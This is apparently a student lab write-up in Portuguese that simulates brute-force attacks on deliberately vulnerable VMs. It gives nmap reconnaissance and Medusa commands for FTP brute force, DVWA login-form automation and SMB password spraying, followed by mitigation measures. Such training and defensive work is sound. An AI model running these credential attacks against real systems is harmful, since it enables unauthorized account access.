# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático feito para o desafio da DIO com o objetivo de simular ataques de força bruta e propor medidas de mitigação.

Todos os testes foram executados em laboratório local isolado, utilizando máquinas virtuais intencionalmente vulneráveis (Metasploitable 2 e DVWA).

# 1. Arquitetura do Laboratório
- **Plataforma:** Proxmox
- **Rede:** Local
- **Atacante:** Kali Linux (`<IP_KALI>`)
- **Alvo:** Metasploitable 2 / DVWA (`<IP_ALVO>`)

# 2. Descoberta e Reconhecimento
Antes dos testes, foi realizado o mapeamento de portas e serviços ativos no alvo:

nmap -sV -p 21,80,139,445 <IP_ALVO>

- **Resultado:** *(print em `/images/01-nmap.png`)*

# 3. Cenários Testados

# 3.1. Força Bruta em FTP (porta 21)
- **Objetivo:** validar credenciais fracas no serviço FTP.
- **Wordlists utilizadas:** `wordlists/users.txt` e `wordlists/pass.txt`.
- **Comando executado:**
```bash
medusa -h <IP_ALVO> -U wordlists/user.txt -P wordlists/pass.txt -M ftp -f
```
- **Resultado:** *(print em `/images/02-ftp.png`)*

### 3.2. Automação em Formulário Web – DVWA (porta 80)
- **Objetivo:** testar automação de tentativas de login no módulo Brute Force do DVWA (nível `low`).
- **Parâmetros mapeados:** `username`, `password`, `Login=Login` e cookie `PHPSESSID`.
- **Comando executado:**
```bash
medusa -h <IP_ALVO> -U wordlists/user.txt -P wordlists/pass.txt -M http \
  -m PAGE:"/dvwa/login.php" \ 
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m "FAIL= Login Failed" -t 6 
```
- **Resultado:** *(print em `/images/03-dvwa.png`)*

### 3.3. Password Spraying em SMB (portas 139/445)
- **Objetivo:** testar uma senha comum contra uma lista de usuários para evitar bloqueios rápidos de conta.
- **Comando executado:**
```bash
medusa -h <IP_ALVO> -U wordlists/user.txt -p "msfadmin" -M smbnt -f
```
- **Resultado:** *(print em `/images/04-smb.png`)*

## 4. Medidas de Mitigação
- **Política de senhas fortes:** exigir comprimento mínimo, complexidade e proibir senhas padrão ou presentes em listas conhecidas.
- **Autenticação multifator (MFA):** aplicar sempre que disponível (especialmente em painéis web e acessos administrativos).
- **Limitação de taxa e bloqueio temporário (*rate limiting* / *lockout*):** bloquear IPs ou contas após X falhas consecutivas (ex.: Fail2ban para serviços expostos).
- **Monitoramento e alertas:** centralizar logs de autenticação (FTP, Web, SMB) e configurar alertas para picos de falhas ou tentativas distribuídas (*password spraying*).
- **Superfície de ataque reduzida:** desabilitar FTP em texto claro (preferir SFTP/SSH), restringir SMB à rede interna/VPN e remover contas padrão ou inativas.
- **Proteção em aplicações web:** adicionar *CSRF token*, atraso progressivo (*backoff*), CAPTCHA após falhas e mensagens genéricas de erro de login.

## 5. Estrutura do Repositório
```text
├── README.md
├── wordlists/
│   ├── user.txt
│   └── pass.txt
└── images/
    ├── 01-nmap.png
    ├── 02-ftp.png
    ├── 03-dvwa.png
    └── 04-smb.png
```
